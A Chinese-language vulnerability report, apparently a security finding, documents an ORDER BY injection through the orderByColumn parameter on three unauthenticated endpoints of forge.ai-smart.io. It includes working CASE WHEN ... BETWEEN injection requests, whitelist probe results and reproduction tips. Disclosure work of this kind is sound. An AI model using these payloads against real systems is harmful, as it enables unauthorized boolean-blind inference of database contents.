# forge.ai-smart.io /collection/mar orderByColumn SQL 表达式注入

## 1. 现象

`/collection/mar` 下三个分页列表接口（`transaction/list`、`invite/list`、`proclamation/list`）把 query 参数
`orderByColumn` 与 `isAsc` 直接拼进 `ORDER BY`：

```
SELECT ... ORDER BY <orderByColumn> <isAsc> LIMIT ...
```

存在一层字符白名单（RuoYi 风格）：

```
Pattern.compile("[a-zA-Z0-9_ ,.]+")     // 实测放行集
```

即：字母、数字、空格、逗号、点、下划线放行；括号 `(` `)`、单双引号、`+ - * | =` 等全部拦截（返回 500，通用 127B 错误体）。
**但不拦截 SQL 关键字**（`case when ... then ... else ... end`、`between and`、`div` 全部可透传）。

## 2. 请求与响应（原始）

### 2.1 基线：orderByColumn 生效

```http
GET /collection/mar/transaction/list?userAddress=0x<wallet>&orderByColumn=id&isAsc=asc HTTP/1.1
Host: forge.ai-smart.io
User-Agent: <modern UA>
（无 Cookie / Authorization）
```

```json
{"success":true,"message":"success","code":200,
 "result":{"total":12,"rows":[{"id":144,...},{"id":145,...},...,{"id":153}]}}
```

```http
GET /collection/mar/transaction/list?userAddress=0x<wallet>&orderByColumn=amount&isAsc=asc HTTP/1.1
```
```json
result.rows ids = [145,146,148,149,150,151,152,260,413,147]
```

### 2.2 CASE 常量谓词 TRUE → id 分支

```http
GET /collection/mar/transaction/list?userAddress=0x<wallet>&isAsc=asc
    &orderByColumn=case%20when%201%20between%200%20and%202%20then%20id%20else%20amount%20end HTTP/1.1
```
```json
result.rows ids = [144,145,146,147,148,149,150,151,152,153]   // 与 ORDER BY id 完全一致
```

### 2.3 只翻转谓词真假 → amount 分支（布尔 oracle）

```http
GET /collection/mar/transaction/list?userAddress=0x<wallet>&isAsc=asc
    &orderByColumn=case%20when%201%20between%202%20and%203%20then%20id%20else%20amount%20end HTTP/1.1
```
```json
result.rows ids = [145,146,148,149,150,151,152,260,413,147]   // 与 ORDER BY amount 完全一致，重复稳定
```

### 2.4 原始拼接旁证

```http
GET /collection/mar/transaction/list?userAddress=0x<wallet>&orderByColumn=nosuchcol&isAsc=asc HTTP/1.1
```
```json
HTTP/1.1 500
{"timestamp":1794334182123,"status":500,"error":"Internal Server Error","message":"","path":"/collection/mar/transaction/list"}
```
Spring 全局异常处理吞掉 SQL 原文，不回显语句 —— 因此只能用行序差分判定。

### 2.5 白名单探测结果

| orderByColumn / isAsc | HTTP |
|---|---|
| `id`、`amount`、`id,amount`、`id div 2` | 200 |
| `(id)`、`id+1`、`id-0`、`id*1`、`id\|0`、`1=1`、`id=1`、`id'` | 500 |
| `asc,(select 1)`、`asc,sleep(0.3)`、`asc,extractvalue(...)` | 500 |
| `asc,id div 1` | 200 |

结论：`isAsc` 走同一白名单，无法借它夹带括号/函数；`=` 与括号被拦，所以常量谓词必须用 `BETWEEN a AND b` 构造。

### 2.6 另两个接口复现

```http
GET /collection/mar/invite/list?isAsc=asc
    &orderByColumn=case%20when%201%20between%200%20and%202%20then%20id%20else%20address%20end
```
- total=34；TRUE 分支 ids `[9681,6897,3154,...]`（body 3197B）；FALSE（else address）ids `[4082,9377,...]`（2943B）。

```http
GET /collection/mar/proclamation/list?orderByColumn=case%20when%201%20between%200%20and%202%20then%20id%20else%20title%20end&isAsc=asc
```
- TRUE → id 序 `[10,100,101,11,...]`；FALSE → title 序 `[89,65,22,21,...]`。

## 3. 判定逻辑

1. `orderByColumn=id` 与 `orderByColumn=amount` 返回**严格不同**的行序 → 列名以标识符形式进入 SQL（不是前端排序、不是纯回显）。
2. `CASE WHEN 1 BETWEEN 0 AND 2` 与 `CASE WHEN 1 BETWEEN 2 AND 3`（只翻转常量真假）分别精确复现上面两条基线行序，且重复请求一致 → 任意 SQL 表达式被执行，构成稳定布尔 oracle。
3. `orderByColumn=nosuchcol` → 500，而合法列 200 → 确认原始字符串拼接。

## 4. 影响评估

- 三个接口全部零凭证（无 token / Cookie），任意人可打。
- 受白名单限制（无括号、无引号、无运算符、无函数、无子查询、无字符串字面量），无法做 UNION / 报错型 / 时间盲，也无法提取 schema 或凭据。
- 实际能力 = 基于当前表已有列的布尔型盲目推断（可判 `amount`/`id` 等列之间的区间关系、可用 `address`/`title` 列做跨列比较），属非预期表达式注入，故定 medium。

## 5. 复现踩坑

- 未加 `--noproxy '*'` → 代理页 / TLS 重置，误判无注入。
- userAddress 取了一个本表无数据的地址 → rows 为空，所有分支行序相同，差分全失效。
- 用 `1=1` 造谓词 → `=` 被白名单拦成 500；必须用 `BETWEEN`。
- 期待 SQL 报错回显 → Spring 全局异常处理不吐原文，只能看行序。